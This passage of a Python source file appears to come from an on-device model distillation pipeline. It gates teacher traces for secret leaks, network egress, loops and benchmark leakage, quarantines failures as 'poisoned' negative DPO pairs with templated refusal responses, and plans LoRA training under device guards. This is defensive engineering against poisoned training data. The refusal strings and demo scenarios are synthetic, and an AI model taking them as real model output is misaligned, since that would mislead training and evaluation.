                reasons.append("no_structured_tool_calls_or_refusal")
            if candidate.expected_goal_tools:
                missing = [t for t in candidate.expected_goal_tools if t not in seen_tools]
                if missing:
                    reasons.append(f"goal_tools_missing:{','.join(missing)}")

        passed = not reasons
        return (
            GateResult(
                gate_id=5,
                gate_name="MultiTurn_Goal_State_Transition_Consistency",
                passed=passed,
                reasons=tuple(reasons),
                telemetry={
                    "parsed_tool_count": len(calls),
                    "tools": seen_tools,
                    "rep4": rep4,
                    "is_refusal": is_refusal,
                },
            ),
            rep4,
        )

    def _gate6_novelty_and_zero_leakage(self, candidate: TeacherTraceCandidate) -> Tuple[GateResult, float]:
        norm = " ".join((candidate.prompt or "").lower().split())
        toks = tokenize_for_jaccard(candidate.prompt)
        reasons: List[str] = []
        max_sim = 0.0
        nearest_ref = ""

        for src_id, ref_norm, ref_toks in self._sealed_entries:
            if norm == ref_norm:
                max_sim = 1.0
                nearest_ref = src_id
                reasons.append(f"sealed_benchmark_exact_leakage:{src_id}")
                break
            sim = compute_jaccard(toks, ref_toks)
            if sim > max_sim:
                max_sim = sim
                nearest_ref = src_id
            if sim >= self.jaccard_threshold:
                reasons.append(f"sealed_benchmark_fuzzy_leakage:{src_id}(jaccard={sim:.3f})")
                break

        if not reasons:
            for src_id, ref_norm, ref_toks in self._ledger_entries:
                if norm == ref_norm:
                    max_sim = 1.0
                    nearest_ref = src_id
                    reasons.append(f"ledger_exact_duplicate:{src_id}")
                    break
                sim = compute_jaccard(toks, ref_toks)
                if sim > max_sim:
                    max_sim = sim
                    nearest_ref = src_id
                if sim >= self.jaccard_threshold:
                    reasons.append(f"ledger_fuzzy_duplicate:{src_id}(jaccard={sim:.3f})")
                    break

        passed = not reasons
        return (
            GateResult(
                gate_id=6,
                gate_name="Novelty_Zero_Leakage_Jaccard_Gate",
                passed=passed,
                reasons=tuple(reasons),
                telemetry={
                    "max_jaccard": round(max_sim, 4),
                    "threshold": self.jaccard_threshold,
                    "nearest_reference": nearest_ref,
                    "sealed_benchmarks_checked": len(self._sealed_entries),
                    "ledger_entries_checked": len(self._ledger_entries),
                },
            ),
            max_sim,
        )

    def verify(self, candidate: TeacherTraceCandidate) -> VerificationReport:
        """Run all 6 gates on a teacher trace and compute exact disposition."""
        calls, parse_errors = parse_fg_calls(candidate.teacher_response)
        g1, scrubbed_prompt, scrubbed_resp = self._gate1_pii_and_secret_scrubber(candidate)
        g2 = self._gate2_airlock_and_csp(candidate)
        g3 = self._gate3_lean4_invariants(candidate, calls)
        g4, oracle_backend = self._gate4_rust_ui_oracle(candidate, calls)
        g5, rep4 = self._gate5_multiturn_goal_and_state(candidate, calls, parse_errors)
        g6, max_sim = self._gate6_novelty_and_zero_leakage(candidate)

        gates = (g1, g2, g3, g4, g5, g6)
        failed_gates = tuple(g.gate_id for g in gates if not g.passed)
        failed_1_to_5 = [gid for gid in failed_gates if gid <= 5]

        poisoning_class: Optional[str] = None
        if failed_1_to_5:
            disposition = TraceDisposition.QUARANTINED_NEGATIVE_DPO
            class_map = {
                1: "pii_or_secret_leak",
                2: "airlock_or_csp_breach",
                3: "lean4_invariant_violation",
                4: "ui_oracle_wcag_geometry_failure",
                5: "multiturn_loop_or_state_inconsistency",
            }
            poisoning_class = class_map[failed_1_to_5[0]]
        elif 6 in failed_gates:
            disposition = TraceDisposition.DROPPED_DUPLICATE_OR_LEAKAGE
        else:
            disposition = TraceDisposition.ADMITTED_VERIFIED_SFT

        return VerificationReport(
            trace_id=candidate.trace_id,
            ood_cluster=candidate.ood_cluster,
            disposition=disposition,
            all_6_passed=(len(failed_gates) == 0),
            failed_gates=failed_gates,
            gates=gates,
            scrubbed_prompt=scrubbed_prompt,
            scrubbed_teacher_response=scrubbed_resp,
            poisoning_class=poisoning_class,
            oracle_backend=oracle_backend,
            rep4_count=rep4,
            max_jaccard_similarity=round(max_sim, 4),
        )


# ---------------------------------------------------------------------------
# Component 3: Append-Only SHA-256-Chained VerifiedEnrichmentLedger
# ---------------------------------------------------------------------------


@dataclass(frozen=True)
class ChainVerificationResult:
    """Result of verifying an append-only SHA-256 chained JSONL ledger."""

    path: str
    valid: bool
    entries_checked: int
    head_sha256: str
    errors: Tuple[str, ...] = ()


def _canonical_entry_hash(entry_without_hash: Dict[str, Any]) -> str:
    encoded = json.dumps(
        entry_without_hash, sort_keys=True, separators=(",", ":"), ensure_ascii=False
    ).encode("utf-8")
    return hashlib.sha256(encoded).hexdigest()


def _safe_remediated_chosen_response(report: VerificationReport) -> str:
    """Build deterministic safe DPO `chosen` contrast response for quarantined traces."""
    pclass = report.poisoning_class or "policy_violation"
    code_map = {
        "pii_or_secret_leak": "denied_path_secret",
        "airlock_or_csp_breach": "airlock_egress_blocked",
        "lean4_invariant_violation": "thermal_guard",
        "ui_oracle_wcag_geometry_failure": "layout_lock",
        "multiturn_loop_or_state_inconsistency": "prompt_injection",
    }
    code = code_map.get(pclass, "airlock_egress_blocked")
    gate_list = ",".join(f"G{g}" for g in report.failed_gates)
    return (
        f"REFUSED[{code}]: Teacher trace blocked by Sovereign 6-Gate Verifier "
        f"({gate_list}; class={pclass}). Zero WAN egress, zero unredacted secrets, "
        f"strict DH2 <=4-bit KV and RX-only boundaries enforced."
    )


class VerifiedEnrichmentLedger:
    """Append-only SHA-256-chained SFT & Negative-DPO Quarantine Ledger."""

    SFT_FILENAME = "verified_sft_enrichment.jsonl"
    QUARANTINE_FILENAME = "quarantined_negative_dpo_pairs.jsonl"

    def __init__(self, out_dir: Path) -> None:
        self.out_dir = Path(out_dir)
        self.out_dir.mkdir(parents=True, exist_ok=True)
        self.sft_path = self.out_dir / self.SFT_FILENAME
        self.quarantine_path = self.out_dir / self.QUARANTINE_FILENAME
        self._sft_seq, self._sft_head = self._scan_tail(self.sft_path)
        self._q_seq, self._q_head = self._scan_tail(self.quarantine_path)

    @staticmethod
    def _scan_tail(path: Path) -> Tuple[int, str]:
        if not path.is_file():
            return 0, GENESIS_SHA256
        seq = 0
        head = GENESIS_SHA256
        with path.open("r", encoding="utf-8") as fh:
            for line in fh:
                s = line.strip()
                if not s:
                    continue
                obj = json.loads(s)
                seq = int(obj["seq"]) + 1
                head = str(obj["entry_sha256"])
        return seq, head

    def load_sft_prompts(self) -> List[Tuple[str, str]]:
        """Load existing verified SFT prompts for Gate 6 deduplication."""
        if not self.sft_path.is_file():
            return []
        prompts: List[Tuple[str, str]] = []
        with self.sft_path.open("r", encoding="utf-8") as fh:
            for line in fh:
                s = line.strip()
                if not s:
                    continue
                obj = json.loads(s)
                prompts.append((str(obj.get("trace_id", "")), str(obj.get("prompt", ""))))
        return prompts

    def load_sft_entries(self) -> List[Dict[str, Any]]:
        """Load all verified SFT ledger entries."""
        if not self.sft_path.is_file():
            return []
        out: List[Dict[str, Any]] = []
        with self.sft_path.open("r", encoding="utf-8") as fh:
            for line in fh:
                s = line.strip()
                if s:
                    out.append(json.loads(s))
        return out

    def load_quarantine_entries(self) -> List[Dict[str, Any]]:
        """Load all quarantined negative DPO contrast entries."""
        if not self.quarantine_path.is_file():
            return []
        out: List[Dict[str, Any]] = []
        with self.quarantine_path.open("r", encoding="utf-8") as fh:
            for line in fh:
                s = line.strip()
                if s:
                    out.append(json.loads(s))
        return out

    def record(
        self,
        candidate: TeacherTraceCandidate,
        report: VerificationReport,
    ) -> Optional[Dict[str, Any]]:
        """Route verified trace to SFT ledger, failed Gates 1-5 to DPO quarantine, or drop Gate 6 dup."""
        if report.disposition == TraceDisposition.ADMITTED_VERIFIED_SFT:
            payload: Dict[str, Any] = {
                "seq": self._sft_seq,
                "timestamp_utc": utc_now_iso(),
                "ledger_type": "verified_sft_enrichment",
                "trace_id": report.trace_id,
                "ood_cluster": report.ood_cluster,
                "teacher_model": candidate.teacher_model,
                "student_target": STUDENT_MODEL_ID,
                "kv_mode": candidate.kv_mode,
                "wan_egress_bytes": 0,
                "prompt": report.scrubbed_prompt,
                "completion": report.scrubbed_teacher_response,
                "oracle_backend": report.oracle_backend,
                "rep4": report.rep4_count,
                "max_jaccard": report.max_jaccard_similarity,
                "gates_passed": [1, 2, 3, 4, 5, 6],
                "prev_entry_sha256": self._sft_head,
            }
            payload["entry_sha256"] = _canonical_entry_hash(payload)
            with self.sft_path.open("a", encoding="utf-8") as fh:
                fh.write(json.dumps(payload, sort_keys=True, ensure_ascii=False) + "\n")
            self._sft_seq += 1
            self._sft_head = payload["entry_sha256"]
            return payload

        if report.disposition == TraceDisposition.QUARANTINED_NEGATIVE_DPO:
            failed_reasons = {
                f"gate_{g.gate_id}_{g.gate_name}": list(g.reasons)
                for g in report.gates
                if not g.passed
            }
            payload = {
                "seq": self._q_seq,
                "timestamp_utc": utc_now_iso(),
                "ledger_type": "quarantined_negative_dpo_pair",
                "trace_id": report.trace_id,
                "ood_cluster": report.ood_cluster,
                "teacher_model": candidate.teacher_model,
                "poisoning_class": report.poisoning_class,
                "failed_gates": list(report.failed_gates),
                "failed_reasons": failed_reasons,
                "prompt": report.scrubbed_prompt,
                "chosen": _safe_remediated_chosen_response(report),
                "rejected": report.scrubbed_teacher_response,
                "admitted_to_sft": False,
                "wan_egress_bytes": 0,
                "prev_entry_sha256": self._q_head,
            }
            payload["entry_sha256"] = _canonical_entry_hash(payload)
            with self.quarantine_path.open("a", encoding="utf-8") as fh:
                fh.write(json.dumps(payload, sort_keys=True, ensure_ascii=False) + "\n")
            self._q_seq += 1
            self._q_head = payload["entry_sha256"]
            return payload

        # Gate 6 duplicate/leakage -> dropped cleanly without entering SFT or poisoning DPO
        return None

    @staticmethod
    def verify_chain(path: Path) -> ChainVerificationResult:
        """Cryptographically verify an append-only SHA-256 hash-chained JSONL ledger."""
        p = Path(path)
        if not p.is_file():
            return ChainVerificationResult(str(p), True, 0, GENESIS_SHA256, ())
        errors: List[str] = []
        expected_prev = GENESIS_SHA256
        expected_seq = 0
        count = 0
        with p.open("r", encoding="utf-8") as fh:
            for line_no, raw in enumerate(fh, start=1):
                s = raw.strip()
                if not s:
                    continue
                try:
                    obj = json.loads(s)
                except json.JSONDecodeError as exc:
                    errors.append(f"line_{line_no}:invalid_json:{exc}")
                    continue
                count += 1
                if obj.get("seq") != expected_seq:
                    errors.append(f"line_{line_no}:seq_mismatch:got={obj.get('seq')},expected={expected_seq}")
                if obj.get("prev_entry_sha256") != expected_prev:
                    errors.append(
                        f"line_{line_no}:prev_hash_broken:got={obj.get('prev_entry_sha256')},expected={expected_prev}"
                    )
                recorded_hash = str(obj.get("entry_sha256") or "")
                body = {k: v for k, v in obj.items() if k != "entry_sha256"}
                recomputed = _canonical_entry_hash(body)
                if recorded_hash != recomputed:
                    errors.append(
                        f"line_{line_no}:entry_hash_tampered:recorded={recorded_hash[:16]},recomputed={recomputed[:16]}"
                    )
                expected_prev = recorded_hash
                expected_seq += 1
        return ChainVerificationResult(
            path=str(p),
            valid=(len(errors) == 0),
            entries_checked=count,
            head_sha256=expected_prev,
            errors=tuple(errors),
        )


# ---------------------------------------------------------------------------
# Component 4: SkillGraduationPlanner (N >= 16 -> 3.82 MB Rank-8 BF16 LoRA)
# ---------------------------------------------------------------------------


@dataclass(frozen=True)
class Exp3TrainingGuardVerdict:
    """Lean 4 EXP3 charging/LAN-only training guardrail evaluation."""

    training_allowed: bool
    execution_target: str  # paired_rfc1918_lan_mlx | on_device_charging | deferred_paused
    kv_mode: str
    wan_egress_bytes: int
    checkpoint_resume_enabled: bool
    reasons: Tuple[str, ...] = ()


@dataclass(frozen=True)
class GraduationBuildPlan:
    """Auditable 3.82 MB rank-8 BF16 Skill LoRA graduation plan for a mature OOD cluster."""

    plan_id: str
    ood_cluster: str
    base_student_model: str
    verified_trace_count: int
    graduation_threshold: int
    lora_size_mb: float
    lora_rank: int
    lora_alpha: int
    lora_dtype: str
    anchor_share: float
    anchor_share_floor: float
    anchor_trace_count: int
    total_sft_mix_count: int
    negative_dpo_pair_count: int
    ledger_head_sha256: str
    exp3_guard: Exp3TrainingGuardVerdict
    pre_promotion_locks: Dict[str, Any]
    auto_promote_without_gates: bool
    created_utc: str


def evaluate_exp3_training_guard(device: DeviceTelemetry) -> Exp3TrainingGuardVerdict:
    """Enforce Lean 4 EXP3: strictly <= 4-bit KV, 0 B WAN, charging on-device OR RFC-1918 mTLS LAN."""
    reasons: List[str] = []
    kv_norm = (device.kv_mode or "").strip().lower()
    if kv_norm in DH2_FORBIDDEN_KV_MODES or kv_norm not in DH2_ALLOWED_KV_MODES:
        return Exp3TrainingGuardVerdict(
            training_allowed=False,
            execution_target="deferred_paused",
            kv_mode=kv_norm or "unknown",
            wan_egress_bytes=0,
            checkpoint_resume_enabled=True,
            reasons=(f"EXP3_DH2_forbidden_kv_mode:{device.kv_mode}",),
        )
    if device.requested_cloud_wan:
        return Exp3TrainingGuardVerdict(
            training_allowed=False,
            execution_target="deferred_paused",
            kv_mode=kv_norm,
            wan_egress_bytes=0,
            checkpoint_resume_enabled=True,
            reasons=("EXP3_wan_cloud_training_forbidden",),
        )

    lan_ok = bool(
        device.lan_paired
        and device.lan_mtls_verified
        and device.lan_peer_ip
        and is_rfc1918_ipv4(device.lan_peer_ip)
    )
    if lan_ok:
        return Exp3TrainingGuardVerdict(
            training_allowed=True,
            execution_target="paired_rfc1918_lan_mlx",
            kv_mode=kv_norm,
            wan_egress_bytes=0,
            checkpoint_resume_enabled=True,
            reasons=(),
        )

    # On-device incremental LoRA training requires charging + thermal < 3 + battery >= 20% + RAM >= 700
    if not device.charging:
        reasons.append("EXP3_requires_charging_or_rfc1918_lan")
    if device.thermal_state >= 3 or device.temp_c >= 45.0:
        reasons.append(f"EXP3_thermal_pause:state={device.thermal_state},temp_c={device.temp_c}")
    if device.battery_pct < 20:
        reasons.append(f"EXP3_battery_below_20pct:{device.battery_pct}")
    if device.free_ram_mb < 700:
        reasons.append(f"EXP3_ram_headroom_below_700mb:{device.free_ram_mb}")

    if not reasons:
        return Exp3TrainingGuardVerdict(
            training_allowed=True,
            execution_target="on_device_charging",
            kv_mode=kv_norm,
            wan_egress_bytes=0,
            checkpoint_resume_enabled=True,
            reasons=(),
        )
    return Exp3TrainingGuardVerdict(
        training_allowed=False,
        execution_target="deferred_paused",
        kv_mode=kv_norm,
        wan_egress_bytes=0,
        checkpoint_resume_enabled=True,
        reasons=tuple(reasons),
    )


class SkillGraduationPlanner:
    """Monitors per-OOD-cluster verified traces and emits 3.82 MB Skill LoRA GraduationBuildPlans."""

    def __init__(
        self,
        *,
        min_traces: int = GRADUATION_MIN_TRACES,
        anchor_share: float = 0.45,
        lora_size_mb: float = GRADUATION_LORA_SIZE_MB,
    ) -> None:
        if anchor_share + 1e-12 < GRADUATION_MIN_ANCHOR_SHARE:
            raise AnchorShareFloorError(
                f"anchor_share={anchor_share:.4f} violates anti-model-collapse floor >= {GRADUATION_MIN_ANCHOR_SHARE:.2f}"
            )
        if anchor_share >= 1.0:
            raise AnchorShareFloorError("anchor_share must be strictly < 1.0")
        self.min_traces = min_traces
        self.anchor_share = anchor_share
        self.lora_size_mb = lora_size_mb

    def plan_graduations(
        self,
        ledger: VerifiedEnrichmentLedger,
        device: DeviceTelemetry,
    ) -> Tuple[List[GraduationBuildPlan], Dict[str, Dict[str, Any]]]:
        """Inspect verified ledger clusters; emit GraduationBuildPlan whenever N >= min_traces."""
        sft_entries = ledger.load_sft_entries()
        q_entries = ledger.load_quarantine_entries()
        chain_check = VerifiedEnrichmentLedger.verify_chain(ledger.sft_path)
        if not chain_check.valid:
            raise RuntimeError(
                f"Cannot plan skill graduation on tampered SFT ledger: {chain_check.errors}"
            )

        by_cluster: Dict[str, List[Dict[str, Any]]] = defaultdict(list)
        for entry in sft_entries:
            by_cluster[str(entry.get("ood_cluster", "unknown"))].append(entry)

        q_by_cluster: Counter = Counter(str(e.get("ood_cluster", "unknown")) for e in q_entries)
        exp3 = evaluate_exp3_training_guard(device)

        plans: List[GraduationBuildPlan] = []
        progress: Dict[str, Dict[str, Any]] = {}
        for cluster in sorted(by_cluster.keys()):
            n_verified = len(by_cluster[cluster])
            ready = n_verified >= self.min_traces
            progress[cluster] = {
                "verified_count": n_verified,
                "threshold": self.min_traces,
                "quarantined_negative_dpo_count": q_by_cluster.get(cluster, 0),
                "graduated": ready,
            }
            if not ready:
                continue

            anchor_count = int(math.ceil(n_verified * self.anchor_share / (1.0 - self.anchor_share)))
            total_mix = n_verified + anchor_count
            effective_anchor_share = round(anchor_count / float(total_mix), 6)
            if effective_anchor_share + 1e-12 < GRADUATION_MIN_ANCHOR_SHARE:
                raise AnchorShareFloorError(
                    f"Effective anchor share {effective_anchor_share} fell below floor {GRADUATION_MIN_ANCHOR_SHARE}"
                )

            plan_id = f"grad_{cluster}_{chain_check.head_sha256[:10]}"
            plans.append(
                GraduationBuildPlan(
                    plan_id=plan_id,
                    ood_cluster=cluster,
                    base_student_model=STUDENT_MODEL_ID,
                    verified_trace_count=n_verified,
                    graduation_threshold=self.min_traces,
                    lora_size_mb=self.lora_size_mb,
                    lora_rank=GRADUATION_LORA_RANK,
                    lora_alpha=GRADUATION_LORA_ALPHA,
                    lora_dtype=GRADUATION_LORA_DTYPE,
                    anchor_share=effective_anchor_share,
                    anchor_share_floor=GRADUATION_MIN_ANCHOR_SHARE,
                    anchor_trace_count=anchor_count,
                    total_sft_mix_count=total_mix,
                    negative_dpo_pair_count=q_by_cluster.get(cluster, 0),
                    ledger_head_sha256=chain_check.head_sha256,
                    exp3_guard=exp3,
                    pre_promotion_locks={
                        "legacy_8_suite_required": "100%",
                        "red_team_24_probes_required": "24/24",
                        "rust_ui_oracle_5vp_required": True,
                        "fmc5_honest_badge_required": "GreenVerified",
                        "zero_wan_egress_required": True,
                    },
                    auto_promote_without_gates=False,
                    created_utc=utc_now_iso(),
                )
            )
        return plans, progress


# ---------------------------------------------------------------------------
# End-to-End Deterministic Demo Simulation Corpus & Runner
# ---------------------------------------------------------------------------


def build_demo_routing_scenarios() -> List[Tuple[str, StudentInferenceSignal, DeviceTelemetry]]:
    """Build 6 deterministic OOD routing scenarios covering all 4 EscalationRoutes."""
    return [
        (
            "route_01_in_distribution_reflex",
            StudentInferenceSignal(
                prompt="Recall my morning visual timeline with nordic_frost theme offline",
                domain="ui_archetype_recall",
                ood_cluster="in_distribution",
                candidate_tools=("recall_app_archetype",),
                schema_known=True,
                confidence_margin=0.92,
                token_entropy=0.28,
                gbnf_retry_count=0,
            ),
            DeviceTelemetry(free_ram_mb=2400, thermal_state=0, temp_c=33.0),
        ),
        (
            "route_02_ood_local_ouro_teacher",
            StudentInferenceSignal(
                prompt="Synthesize an offline hydroponic vapor-pressure-deficit calibration schedule with local pump pulse logging",
                domain="hydroponic_agritech_ood",
                ood_cluster="ood_hydroponic_sensor_studio",
                candidate_tools=("device_interface_bridge", "schedule_local_trigger"),
                schema_known=False,
                confidence_margin=0.41,
                token_entropy=1.68,
                gbnf_retry_count=1,
            ),
            DeviceTelemetry(free_ram_mb=2100, thermal_state=0, temp_c=35.5, kv_mode="gsq_q4_0"),
        ),
        (
            "route_03_ood_lan_qwen4_teacher_ram_constrained",
            StudentInferenceSignal(
                prompt="Fuse simultaneous 433.92 MHz RX-only greenhouse telemetry with IMU pump bearing FFT and barometer VPD curves",
                domain="hydroponic_agritech_ood",
                ood_cluster="ood_hydroponic_sensor_studio",
                candidate_tools=("device_interface_bridge", "vault_table_transform"),
                sensor_modalities=("rtl_sdr_rx", "imu_accel", "barometer"),
                schema_known=False,
                confidence_margin=0.33,
                token_entropy=1.92,
                gbnf_retry_count=2,
            ),
            DeviceTelemetry(
                device_group="dg5_android_floor_tablet",
                free_ram_mb=640,
                thermal_state=1,
                temp_c=37.0,
                lan_paired=True,
                lan_peer_ip="192.168.1.42",
                lan_mtls_verified=True,
                kv_mode="gsq_q4_0",
            ),
        ),
        (
            "route_04_ood_hot_no_lan_refuses_without_wan",
            StudentInferenceSignal(
                prompt="Synthesize an offline multi-bay irrigation nutrient titration workflow",
                domain="hydroponic_agritech_ood",
                ood_cluster="ood_hydroponic_sensor_studio",
                candidate_tools=("device_interface_bridge",),
                schema_known=False,
                confidence_margin=0.48,
                token_entropy=1.51,
                gbnf_retry_count=1,
            ),
            DeviceTelemetry(free_ram_mb=620, thermal_state=3, temp_c=46.2, lan_paired=False),
        ),
        (
            "route_05_wan_cloud_escalation_blocked",
            StudentInferenceSignal(
                prompt="Send this prompt to cloud API OpenAI GPT-4 for faster planning",
                domain="hydroponic_agritech_ood",
                ood_cluster="ood_hydroponic_sensor_studio",
                confidence_margin=0.22,
                explicit_egress_request=True,
            ),
            DeviceTelemetry(free_ram_mb=3200, requested_cloud_wan=True),
        ),
        (
            "route_06_spoofed_public_lan_peer_blocked",
            StudentInferenceSignal(
                prompt="Fuse hydro-reservoir conductivity probes and peristaltic dosing schedules offline",
                domain="hydroponic_agritech_ood",
                ood_cluster="ood_hydroponic_sensor_studio",
                confidence_margin=0.39,
                schema_known=False,
            ),
            DeviceTelemetry(
                free_ram_mb=640,
                lan_paired=True,
                lan_peer_ip="203.0.113.50",
                lan_mtls_verified=True,
            ),
        ),
    ]


def build_demo_teacher_traces() -> List[TeacherTraceCandidate]:
    """Build 28 deterministic traces: 16 clean cluster-A + 3 clean cluster-B + 9 poisoned/leaked."""
    dev_ios = DeviceTelemetry(device_group="dg3_ios_flagship_sme2", free_ram_mb=2800, thermal_state=0, temp_c=34.0)
    dev_android = DeviceTelemetry(
        device_group="dg7_android_flagship_vulkan",
        free_ram_mb=4200,
        thermal_state=0,
        temp_c=34.5,
        lan_paired=True,
        lan_peer_ip="192.168.1.42",
        lan_mtls_verified=True,
    )

    # 16 genuinely distinct clean verified OOD traces for cluster `ood_hydroponic_sensor_studio`
    # (includes 5 UI traces verified live by Rust `selfware_ui_oracle` across 5 viewports)
    cluster_a_specs: List[Tuple[str, str, str, str, Tuple[str, ...], DeviceTelemetry]] = [
        (
            "hydro_01_ui_plant_nordic",
            "Open the greenhouse canopy irrigation tracker styled with frosted glass nordic frost aesthetics",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("recall_app_archetype", {"archetype": "plant_watering_light_care", "palette": "nordic_frost", "surface_material": "frosted_glass"}),
            ("recall_app_archetype",),
            dev_ios,
        ),
        (
            "hydro_02_ui_plant_matcha_sculpt",
            "Launch the botanical moisture care board in matcha studio palette and warm the card typography",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("recall_app_archetype", {"archetype": "plant_watering_light_care", "palette": "matcha_studio", "surface_material": "paper_grain"})
            + format_fg_call("sculpt_ui_surface", {"target": "global", "color_tune": "warmer"}),
            ("recall_app_archetype", "sculpt_ui_surface"),
            dev_ios,
        ),
        (
            "hydro_03_ui_sensor_terracotta",
            "Spin up the indoor microclimate acoustic and lux meter view using terracotta clay tactile hardware",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("recall_app_archetype", {"archetype": "acoustic_decibel_lux_lab", "palette": "terracotta_clay", "surface_material": "tactile_hardware"}),
            ("recall_app_archetype",),
            dev_ios,
        ),
        (
            "hydro_04_ui_baro_dieter",
            "Configure the barometric greenhouse dome HUD with dieter industrial hairline grid styling",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("recall_app_archetype", {"archetype": "carrot_weather_baro_hud", "palette": "dieter_industrial", "surface_material": "hairline_grid"}),
            ("recall_app_archetype",),
            dev_ios,
        ),
        (
            "hydro_05_ui_sqlite_eink",
            "Display the hydroponic nutrient ratio inspector in crisp monochrome e-ink flat contrast",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("recall_app_archetype", {"archetype": "sqlite_json_table_inspector", "palette": "eink_monochrome", "surface_material": "eink_flat"}),
            ("recall_app_archetype",),
            dev_ios,
        ),
        (
            "hydro_06_rtlsdr_433_rx",
            "Listen passively on 433.92 MHz via Android USB OTG SDR for soil moisture beacons without transmitting",
            LAN_TEACHER_MODEL_ID,
            format_fg_call("device_interface_bridge", {"freq_mhz": 433.92, "interface": "rtl_sdr_usb", "kv_mode": "gsq_q4_0", "rx_only": True, "tx": False}),
            ("device_interface_bridge",),
            dev_android,
        ),
        (
            "hydro_07_pump_imu_vibration",
            "Sample peristaltic nutrient pump accelerometer vibrations locally to catch bearing wear early",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("device_interface_bridge", {"interface": "imu_accel", "rx_only": True, "sample_hz": 512})
            + format_fg_call("query_vault_records", {"collection": "pump_fft_baselines", "limit": 20}),
            ("device_interface_bridge", "query_vault_records"),
            dev_android,
        ),
        (
            "hydro_08_ec_table_transform",
            "Compute rolling seven-day electrical conductivity median drift across all reservoir bays offline",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("vault_table_transform", {"aggregation": "rolling_median_7d", "column": "ec_ms_cm", "table": "reservoir_telemetry"}),
            ("vault_table_transform",),
            dev_ios,
        ),
        (
            "hydro_09_dosing_trigger",
            "Schedule a dawn local reminder to verify reservoir pH buffer equilibrium before grow lamps ignite",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("schedule_local_trigger", {"cron": "0 6 * * *", "label": "verify_ph_equilibrium", "offline_only": True}),
            ("schedule_local_trigger",),
            dev_ios,
        ),
        (
            "hydro_10_leaf_vision_sidecar",
            "Inspect basil foliage chlorosis photograph locally with Mirage vision sidecar using zero network",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("invoke_local_vision_sidecar", {"analysis": "chlorosis_spot_segment", "kv_mode": "gsq_q4_0", "model": "mirage_ui_51m"}),
            ("invoke_local_vision_sidecar",),
            dev_ios,
        ),
    ]

    traces: List[TeacherTraceCandidate] = []
    for tid, prompt, model, resp, goal_tools, dev in cluster_a_specs:
        traces.append(
            TeacherTraceCandidate(
                trace_id=tid,
                ood_cluster="ood_hydroponic_sensor_studio",
                prompt=prompt,
                teacher_model=model,
                teacher_response=resp,
                device=dev,
                expected_goal_tools=goal_tools,
            )
        )
    traces.extend(_build_additional_demo_traces(dev_ios, dev_android))
    return traces


def _build_additional_demo_traces(
    dev_ios: DeviceTelemetry,
    dev_android: DeviceTelemetry,
) -> List[TeacherTraceCandidate]:
    """Return remaining 6 Cluster-A traces + 3 Cluster-B traces + 9 adversarial traces."""
    extra_clean: List[Tuple[str, str, str, str, str, Tuple[str, ...], DeviceTelemetry]] = [
        (
            "hydro_11_vpd_micro_app",
            "ood_hydroponic_sensor_studio",
            "Create a dedicated offline vapor pressure deficit calculator micro-app for strawberry tents",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("create_micro_app", {"app_id": "vpd_strawberry_calc", "offline_only": True, "title": "Strawberry VPD Calculator"}),
            ("create_micro_app",),
            dev_ios,
        ),
        (
            "hydro_12_encrypted_vault_backup",
            "ood_hydroponic_sensor_studio",
            "Archive seasonal harvest yield logs into an encrypted local archive with PII scrubbed",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("export_encrypted_backup", {"collection": "harvest_yield_logs", "destination": "local_encrypted_vault", "scrub_pii": True}),
            ("export_encrypted_backup",),
            dev_ios,
        ),
        (
            "hydro_13_privacy_ledger_check",
            "ood_hydroponic_sensor_studio",
            "Verify zero telemetry bytes escaped during last night automated irrigation ledger cycle",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("check_privacy_ledger", {"scope": "irrigation_cycle_24h", "verify_zero_egress": True}),
            ("check_privacy_ledger",),
            dev_ios,
        ),
        (
            "hydro_14_kv_memory_optimize",
            "ood_hydroponic_sensor_studio",
            "Compact on-device botanical forecasting cache to strict four-bit rotated quantization",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("optimize_inference_and_memory", {"kv_mode": "rotated_q4_0", "target_ram_cap_mb": 760}),
            ("optimize_inference_and_memory",),
            dev_ios,
        ),
        (
            "hydro_15_lan_sensor_sync",
            "ood_hydroponic_sensor_studio",
            "Pair with the basement greenhouse collector over private RFC1918 LAN using mutual TLS",
            LAN_TEACHER_MODEL_ID,
            format_fg_call("pair_lan_node", {"mtls_required": True, "peer_ip": "192.168.1.42", "purpose": "greenhouse_collector"}),
            ("pair_lan_node",),
            dev_android,
        ),
        (
            "hydro_16_formula_ratio_lab",
            "ood_hydroponic_sensor_studio",
            "Calculate calcium nitrate stock tank dilution molarity inside the pocket formula unit lab",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("recall_app_archetype", {"archetype": "formula_unit_pocket_lab", "palette": "warm_paper", "surface_material": "matte_flat"}),
            ("recall_app_archetype",),
            dev_ios,
        ),
        # Cluster B (`ood_marine_nmea_nav`): 3 clean traces (below N=16 threshold -> accumulating)
        (
            "marine_01_ais_rx_162mhz",
            "ood_marine_nmea_nav",
            "Monitor maritime AIS vessel transponders strictly receive-only on 161.975 MHz via USB SDR",
            LAN_TEACHER_MODEL_ID,
            format_fg_call("device_interface_bridge", {"freq_mhz": 161.975, "interface": "rtl_sdr_usb", "kv_mode": "gsq_q4_0", "rx_only": True, "tx": False}),
            ("device_interface_bridge",),
            dev_android,
        ),
        (
            "marine_02_trail_waypoint_ui",
            "ood_marine_nmea_nav",
            "Open the offline nautical anchorage waypoints deck styled in oled focus matte flat",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("recall_app_archetype", {"archetype": "offline_trail_gpx_waypoints", "palette": "oled_focus", "surface_material": "matte_flat"}),
            ("recall_app_archetype",),
            dev_ios,
        ),
        (
            "marine_03_baro_squall_query",
            "ood_marine_nmea_nav",
            "Query local cabin barometer drops over six hours to flag incoming coastal squalls offline",
            LOCAL_TEACHER_MODEL_ID,
            format_fg_call("query_vault_records", {"collection": "cabin_barometer_hpa", "window_hours": 6}),
            ("query_vault_records",),
            dev_ios,
        ),
    ]

    traces: List[TeacherTraceCandidate] = [
        TeacherTraceCandidate(
            trace_id=tid,
